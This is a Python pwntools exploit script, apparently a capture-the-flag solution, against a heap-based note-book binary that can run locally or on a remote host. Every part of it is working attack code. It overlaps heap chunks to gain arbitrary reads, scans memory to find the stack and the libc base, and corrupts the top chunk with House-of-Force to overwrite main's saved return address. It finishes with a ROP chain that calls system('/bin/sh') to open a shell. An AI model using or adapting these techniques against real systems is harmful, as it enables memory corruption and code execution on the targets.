#!/usr/bin/env python3
import os
import sys
import glob
import time

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
os.environ.setdefault("XDG_CACHE_HOME", os.path.join(SCRIPT_DIR, ".cache"))
os.environ.setdefault("PWNLIB_NOTERM", "1")

from pwn import *

context.arch = "amd64"
context.log_level = os.getenv("LOG", "info")
context.timeout = float(os.getenv("TIMEOUT", "5"))


def first_existing(paths):
    for path in paths:
        if path and os.path.exists(path):
            return os.path.abspath(path)
    return None


def first_glob(patterns):
    for pattern in patterns:
        hits = sorted(glob.glob(pattern))
        if hits:
            return os.path.abspath(hits[0])
    return None


BIN = os.path.join(SCRIPT_DIR, "prob")
if len(sys.argv) >= 2 and os.path.exists(sys.argv[1]):
    BIN = os.path.abspath(sys.argv[1])
BIN_DIR = os.path.dirname(BIN)

LIBC_FILE = first_existing([
    os.getenv("LIBC", ""),
    os.path.join(BIN_DIR, "libc.so.6"),
    os.path.join(SCRIPT_DIR, "libc.so.6"),
    os.path.join(os.getcwd(), "libc.so.6"),
]) or first_glob([
    os.path.join(BIN_DIR, "libc.so*"),
    os.path.join(SCRIPT_DIR, "libc.so*"),
    os.path.join(os.getcwd(), "libc.so*"),
])

LD_FILE = first_existing([
    os.getenv("LD", ""),
    os.path.join(BIN_DIR, "ld-linux-x86-64.so.2"),
    os.path.join(SCRIPT_DIR, "ld-linux-x86-64.so.2"),
    os.path.join(os.getcwd(), "ld-linux-x86-64.so.2"),
])

if not LIBC_FILE:
    log.failure("Put libc.so.6 beside prob, or run with LIBC=./libc.so.6")
    raise SystemExit(1)

libc = ELF(LIBC_FILE, checksec=False)


def envint(name, default):
    value = os.getenv(name)
    return int(value, 0) if value else default


def start():
    if len(sys.argv) == 3 and sys.argv[2].isdigit():
        return remote(sys.argv[1], int(sys.argv[2]))

    if os.getenv("USE_LD") == "1":
        if not LD_FILE:
            log.failure("USE_LD=1 needs LD=./ld-linux-x86-64.so.2")
            raise SystemExit(1)
        return process([LD_FILE, "--library-path", os.path.dirname(LIBC_FILE), BIN])

    return process(BIN)


p = start()
p.recvuntil(b"cmd > ")


def cmd(choice):
    p.sendline(str(choice).encode() if isinstance(choice, int) else choice)


def sla(prompt, value):
    p.sendlineafter(prompt, str(value).encode() if isinstance(value, int) else value)


def switch(book):
    cmd(0)
    sla(b"Book: ", book)
    p.recvuntil(b"cmd > ")


def write_note(slot, size, data):
    assert 0 < len(data) <= size
    cmd(1)
    sla(b"slot: ", slot)
    sla(b"size: ", size)
    p.sendafter(b"data: ", data)
    p.recvuntil(b"cmd > ")


def erase(slot):
    cmd(3)
    sla(b"slot: ", slot)
    p.recvuntil(b"cmd > ")


def read_note_maybe(slot):
    cmd(2)
    sla(b"slot: ", slot)
    return p.recvuntil(b"\ncmd > ", drop=True)


def read_note_exact(slot, size):
    cmd(2)
    sla(b"slot: ", slot)
    data = p.recvn(size)
    p.recvuntil(b"\ncmd > ")
    return data


def p64x(value):
    return p64(value & 0xffffffffffffffff)


def u64x(data):
    return u64(data[:8].ljust(8, b"\x00"))


# Stage 1: reliable overlap into book1.
#
# The buggy consolidation creates A + 2*B + C.  SLOTS=32 keeps the overwrite
# below a normal TCP MSS while controlling 32 Note entries in book1.
CTRL_SLOTS = envint("SLOTS", 32)
if not 4 <= CTRL_SLOTS <= 40:
    log.failure("SLOTS must be between 4 and 40")
    raise SystemExit(1)

A1_ALSZ = 0x30
C1_ALSZ = 0x30
B1_ALSZ = 0x10 + CTRL_SLOTS * 0x10
A1_USZ = A1_ALSZ - 0x10
B1_USZ = B1_ALSZ - 0x10
C1_USZ = C1_ALSZ - 0x10
OVL1_USZ = A1_ALSZ + 2 * B1_ALSZ + C1_ALSZ - 0x10
BOOK1_OFF = A1_ALSZ + B1_ALSZ + C1_ALSZ
BOOK1_HDR = BOOK1_OFF - 0x10
CTRL_BYTES = OVL1_USZ - BOOK1_OFF
D0_OFF = 0x310 + A1_ALSZ + B1_ALSZ + C1_ALSZ + 0x310 + 0x10
CUR_TOP_AFTER_STAGE1_OFF = D0_OFF + 0x20

log.info(
    f"stage1 layout: slots={CTRL_SLOTS} B={hex(B1_ALSZ)} "
    f"ovl_user={hex(OVL1_USZ)} book1_off={hex(BOOK1_OFF)}"
)


def make_overlap():
    switch(0)
    write_note(0, A1_USZ, b"A" * A1_USZ)
    write_note(1, B1_USZ, b"B" * B1_USZ)
    write_note(2, C1_USZ, b"C" * C1_USZ)

    switch(1)
    write_note(0, 0x20, b"D0" * 0x10)

    switch(0)
    erase(0)
    erase(1)
    erase(2)

    write_note(0, OVL1_USZ, b"Z")
    leak = read_note_maybe(0)
    if len(leak) < BOOK1_OFF + 16:
        log.failure(f"overlap leak too short: {len(leak)}")
        p.interactive()
        raise SystemExit(1)

    d0_ptr = u64x(leak[BOOK1_OFF + 8:BOOK1_OFF + 16])
    heap_base = d0_ptr - D0_OFF
    curr_top = heap_base + CUR_TOP_AFTER_STAGE1_OFF
    log.success(f"book1 note0 data = {hex(d0_ptr)}")
    log.success(f"Cage heap base   = {hex(heap_base)}")
    log.success(f"Cage current top = {hex(curr_top)}")
    return heap_base, curr_top


heap_base, curr_top = make_overlap()


def refill_stage1(book1_payload=b""):
    assert len(book1_payload) <= CTRL_BYTES
    buf = bytearray(b"P" * OVL1_USZ)
    buf[BOOK1_HDR:BOOK1_HDR + 8] = p64x(C1_ALSZ)
    buf[BOOK1_HDR + 8:BOOK1_HDR + 16] = p64x(0x311)
    buf[BOOK1_OFF:BOOK1_OFF + len(book1_payload)] = book1_payload

    switch(0)
    erase(0)
    write_note(0, OVL1_USZ, bytes(buf))


def set_book1_slots(entries):
    assert len(entries) <= CTRL_SLOTS
    payload = b"".join(p64x(size) + p64x(addr) for addr, size in entries)
    refill_stage1(payload)


def read_slots_probe(count):
    req = b"".join(b"2\n" + str(i).encode() + b"\n" for i in range(count))
    p.send(req)
    outs = []
    for _ in range(count):
        p.recvuntil(b"slot: ")
        outs.append(p.recvuntil(b"\ncmd > ", drop=True))
    return outs


def batch_probe(addrs, size=1):
    assert 0 < size <= 4
    set_book1_slots([(addr, size) for addr in addrs])
    switch(1)
    return read_slots_probe(len(addrs))


def read_exact(addr, size):
    set_book1_slots([(addr, size)])
    switch(1)
    return read_note_exact(0, size)


def batch_read_exact(entries):
    set_book1_slots(entries)
    switch(1)
    req = b"".join(b"2\n" + str(i).encode() + b"\n" for i in range(len(entries)))
    p.send(req)
    outs = []
    for _addr, size in entries:
        p.recvuntil(b"slot: ")
        outs.append(p.recvn(size))
        p.recvuntil(b"\ncmd > ")
    return outs


demo = read_exact(heap_base + 0x10, 8)
log.success("arb_read sanity: " + demo.hex())


def looks_like_user_ptr(value):
    return 0x700000000000 <= value < 0x800000000000


def validate_libc_base(base):
    if base & 0xfff:
        return False
    if not looks_like_user_ptr(base):
        return False
    return batch_probe([base], 4)[0] == b"\x7fELF"


PRIMARY_MAIN_RET_OFFS = set()
if "__libc_init_first" in libc.sym:
    PRIMARY_MAIN_RET_OFFS.add(libc.sym["__libc_init_first"] + 0x8a)
PRIMARY_MAIN_RET_OFFS.add(0x2a1ca)

LIBC_RET_OFFS = set(PRIMARY_MAIN_RET_OFFS)
if "__libc_start_main" in libc.sym:
    start_main = libc.sym["__libc_start_main"]
    for add in (0x80, 0x85, 0x8a, 0xf3, 0x13a):
        LIBC_RET_OFFS.add(start_main + add)
for off in (0x2a280, 0x2a285, 0x2a28a, 0x2a2f3, 0x2a33a):
    LIBC_RET_OFFS.add(off)


def stack_lows():
    forced = os.getenv("STACK_LO")
    if forced:
        return [int(forced, 0)]
    return [
        0x7fffe0000000,  # fast path: top 512 MiB
        0x7fff00000000,  # top 4 GiB
        0x7ffe00000000,  # top 8 GiB
        0x7ffc00000000,  # top 16 GiB
    ]


def stack_steps():
    forced = os.getenv("STACK_STEP")
    if forced:
        return [int(forced, 0)]
    return [0x100000, 0x10000]


def scan_stack_range(hi, lo, step):
    cur = hi & ~0xfff
    lo &= ~0xfff
    total = max(1, ((cur - lo) // step) + 1)
    done = 0
    t0 = time.time()

    while cur >= lo:
        addrs = []
        for idx in range(CTRL_SLOTS):
            addr = (cur - idx * step) & ~0xfff
            if addr < lo:
                break
            addrs.append(addr)

        outs = batch_probe(addrs, 1)
        for addr, out in zip(addrs, outs):
            if out:
                log.success(f"stack probe hit: {hex(addr)} byte={out[:1].hex()}")
                return addr

        done += len(addrs)
        if done and done % (CTRL_SLOTS * 256) == 0:
            rate = done / max(0.001, time.time() - t0)
            log.info(f"stack scan {done}/{total} ({100 * done / total:.1f}%), {rate:.1f} probes/s")

        cur -= step * CTRL_SLOTS

    return None


def extend_stack_mapping(hit):
    lo = hit & ~0xfff
    hi = lo + 0x1000

    while True:
        addrs = [lo - (idx + 1) * 0x1000 for idx in range(CTRL_SLOTS)]
        outs = batch_probe(addrs, 1)
        moved = False
        for addr, out in zip(addrs, outs):
            if not out:
                break
            lo = addr
            moved = True
        if not moved or len([out for out in outs if out]) < len(outs):
            break

    while True:
        addrs = [hi + idx * 0x1000 for idx in range(CTRL_SLOTS)]
        outs = batch_probe(addrs, 1)
        moved = False
        for addr, out in zip(addrs, outs):
            if not out:
                break
            hi = addr + 0x1000
            moved = True
        if not moved or len([out for out in outs if out]) < len(outs):
            break

    log.success(f"stack mapping approx: [{hex(lo)}, {hex(hi)}) size={hex(hi - lo)}")
    return lo, hi


def find_stack_mapping():
    high = envint("STACK_HI", 0x7ffffffff000)
    min_size = envint("MIN_STACK_MAP", 0x10000)

    for step in stack_steps():
        prev_lo = high
        for low in stack_lows():
            scan_hi = prev_lo
            while scan_hi > low:
                log.info(f"scanning stack [{hex(low)}, {hex(scan_hi)}] step={hex(step)}")
                hit = scan_stack_range(scan_hi, low, step)
                if hit is None:
                    break

                map_lo, map_hi = extend_stack_mapping(hit)
                map_size = map_hi - map_lo
                if map_size >= min_size:
                    return map_lo, map_hi

                log.info(f"skipping small high mapping size={hex(map_size)}")
                scan_hi = map_lo - step

            prev_lo = low - step

    return None, None


def iter_pages(lo, hi):
    page = lo & ~0xfff
    while page < hi:
        yield page
        page += 0x1000


def find_libc_from_stack(stack_lo, stack_hi):
    pages = list(iter_pages(stack_lo, stack_hi))
    primary = []
    fallback = []

    log.info(f"dumping {len(pages)} stack pages and searching libc return addresses")
    for idx in range(0, len(pages), CTRL_SLOTS):
        chunk = pages[idx:idx + CTRL_SLOTS]
        datas = batch_read_exact([(page, 0x1000) for page in chunk])
        for page, data in zip(chunk, datas):
            for off in range(0, 0x1000 - 7, 8):
                val = u64x(data[off:off + 8])
                if not looks_like_user_ptr(val):
                    continue

                slot = page + off
                for ret_off in PRIMARY_MAIN_RET_OFFS:
                    base = val - ret_off
                    if (base & 0xfff) == 0 and looks_like_user_ptr(base):
                        primary.append((slot, val, ret_off, base))

                for ret_off in LIBC_RET_OFFS:
                    base = val - ret_off
                    if (base & 0xfff) == 0 and looks_like_user_ptr(base):
                        fallback.append((slot, val, ret_off, base))

    for name, candidates in (("primary", primary), ("fallback", fallback)):
        seen = set()
        log.info(f"{name} libc-ret candidates: {len(candidates)}")
        for slot, val, ret_off, base in candidates:
            if base in seen:
                continue
            seen.add(base)
            if validate_libc_base(base):
                log.success(
                    f"validated libc @ {hex(base)} from stack slot {hex(slot)} "
                    f"val={hex(val)} off={hex(ret_off)}"
                )
                return base, slot if name == "primary" else None

    return None, None


stack_lo, stack_hi = find_stack_mapping()
if stack_lo is None:
    log.failure("Could not find stack mapping. Try STACK_LO=0x7ffa00000000 or STACK_STEP=0x8000.")
    p.interactive()
    raise SystemExit(1)

libc_base, initial_saved_rip = find_libc_from_stack(stack_lo, stack_hi)
if libc_base is None:
    log.failure("Could not derive libc base from stack.")
    p.interactive()
    raise SystemExit(1)

libc.address = libc_base
log.success(f"libc @ {hex(libc.address)}")


def find_saved_rip_near_environ():
    environ_sym = libc.sym.get("environ", None) or libc.sym.get("__environ", None)
    if environ_sym is None:
        log.warning("libc has no environ symbol; using initial stack slot")
        return initial_saved_rip

    envp = u64x(read_exact(environ_sym, 8))
    log.success(f"environ = {hex(envp)}")
    if not (stack_lo <= envp < stack_hi):
        log.warning("environ is outside the probed stack mapping; using initial stack slot")
        return initial_saved_rip

    targets = {libc.address + off for off in PRIMARY_MAIN_RET_OFFS}
    spans = [0x20000, 0x80000, 0x200000, 0x800000, stack_hi - stack_lo]

    for span in spans:
        lo = max(stack_lo, (envp - span) & ~0xfff)
        hi = min(stack_hi, (envp + 0x3000 + 0xfff) & ~0xfff)
        pages = list(iter_pages(lo, hi))
        candidates = []
        log.info(f"searching main saved RIP in stack [{hex(lo)}, {hex(hi)})")

        for idx in range(0, len(pages), CTRL_SLOTS):
            chunk = pages[idx:idx + CTRL_SLOTS]
            datas = batch_read_exact([(page, 0x1000) for page in chunk])
            for page, data in zip(chunk, datas):
                for off in range(0, 0x1000 - 7, 8):
                    val = u64x(data[off:off + 8])
                    if val not in targets:
                        continue
                    saved_rbp = u64x(data[off - 8:off]) if off >= 8 else 0
                    good_rbp = stack_lo <= saved_rbp < stack_hi and (saved_rbp & 0xf) == 0
                    score = 0 if good_rbp else 1
                    candidates.append((score, -(page + off), page + off, saved_rbp))

        if candidates:
            candidates.sort()
            _score, _neg_slot, slot, saved_rbp = candidates[0]
            log.success(f"main saved RIP slot = {hex(slot)} saved_rbp={hex(saved_rbp)}")
            return slot

    return initial_saved_rip


saved_rip = find_saved_rip_near_environ()
if not saved_rip:
    log.failure("Could not find a safe main saved RIP slot.")
    p.interactive()
    raise SystemExit(1)

rop = ROP(libc)
ret = rop.find_gadget(["ret"])[0]
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
binsh = next(libc.search(b"/bin/sh\x00"))
system = libc.sym["system"]
log.info(f"ret={hex(ret)} pop_rdi={hex(pop_rdi)} system={hex(system)} binsh={hex(binsh)}")


# Stage 2: corrupt the current top size, then House-of-Force to saved RIP.
A2_USZ = 0x20
B2_USZ = 0x40
C2_USZ = 0x20
D2_USZ = 0x20
OVL2_USZ = 0xf0
TOP2_HDR_OFF = 0xd0
CUR_TOP_AFTER_STAGE2_OFF = CUR_TOP_AFTER_STAGE1_OFF + 0x30 + 0x50 + 0x30 + 0x30


def corrupt_top_size():
    switch(0)
    write_note(3, A2_USZ, b"a" * A2_USZ)
    write_note(4, B2_USZ, b"b" * B2_USZ)
    write_note(5, C2_USZ, b"c" * C2_USZ)
    write_note(6, D2_USZ, b"d" * D2_USZ)

    erase(3)
    erase(4)
    erase(5)

    buf = bytearray(b"T" * OVL2_USZ)
    d_hdr = TOP2_HDR_OFF - 0x30
    buf[d_hdr:d_hdr + 8] = p64x(0x30)
    buf[d_hdr + 8:d_hdr + 16] = p64x(0x31)
    buf[TOP2_HDR_OFF:TOP2_HDR_OFF + 8] = p64x(0x30)
    buf[TOP2_HDR_OFF + 8:TOP2_HDR_OFF + 16] = p64x(0xffffffffffffffff)
    write_note(3, OVL2_USZ, bytes(buf))

    new_top = heap_base + CUR_TOP_AFTER_STAGE2_OFF
    log.success(f"top size corrupted; top header = {hex(new_top)}")
    return new_top


new_top = corrupt_top_size()
target_payload = saved_rip - 8
target_header = target_payload - 0x10
if target_header & 0xf:
    log.failure(f"unaligned House-of-Force target header: {hex(target_header)}")
    p.interactive()
    raise SystemExit(1)

delta = (target_header - new_top) & 0xffffffffffffffff
filler_user_size = delta - 0x10
log.success(f"House-of-Force payload target = {hex(target_payload)}")
log.info(f"filler user size = {hex(filler_user_size)}")

switch(0)
write_note(7, filler_user_size, b"F")

payload = flat(
    0xdeadbeefdeadbeef,
    ret,
    pop_rdi,
    binsh,
    system,
)
write_note(8, len(payload), payload)

log.success('ROP written; exiting main to trigger system("/bin/sh")')
cmd(6)
p.interactive()
